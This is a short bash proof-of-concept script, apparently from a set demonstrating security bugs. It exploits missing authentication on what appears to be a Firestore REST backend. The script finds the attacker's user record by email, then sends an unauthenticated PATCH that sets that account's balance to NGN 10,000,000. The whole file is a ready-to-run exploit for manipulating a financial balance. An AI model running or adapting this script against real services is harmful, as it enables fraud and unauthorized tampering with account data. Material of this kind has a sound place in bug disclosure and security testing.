#!/usr/bin/env bash
# BUG 1 (write side): give the attacker's account NGN 10,000,000. Still no auth.
source "$(dirname "$0")/_common.sh"
AMOUNT="${1:-10000000}"

ID=$(curl -s "$FS/users" | jq -r "$FLAT | .[] | select(.email==\"$ATTACKER_EMAIL\") | ._id")
[ -n "$ID" ] || { echo "Could not find $ATTACKER_EMAIL (rules locked?)"; exit 1; }

say "PATCH users/$ID balance=$AMOUNT"
curl -s -X PATCH "$FS/users/$ID?updateMask.fieldPaths=balance" \
  -H 'Content-Type: application/json' \
  --data "{\"fields\":{\"balance\":{\"integerValue\":\"$AMOUNT\"}}}" | jq "{balance: .fields.balance}"
echo "Refresh the portal as $ATTACKER_EMAIL."
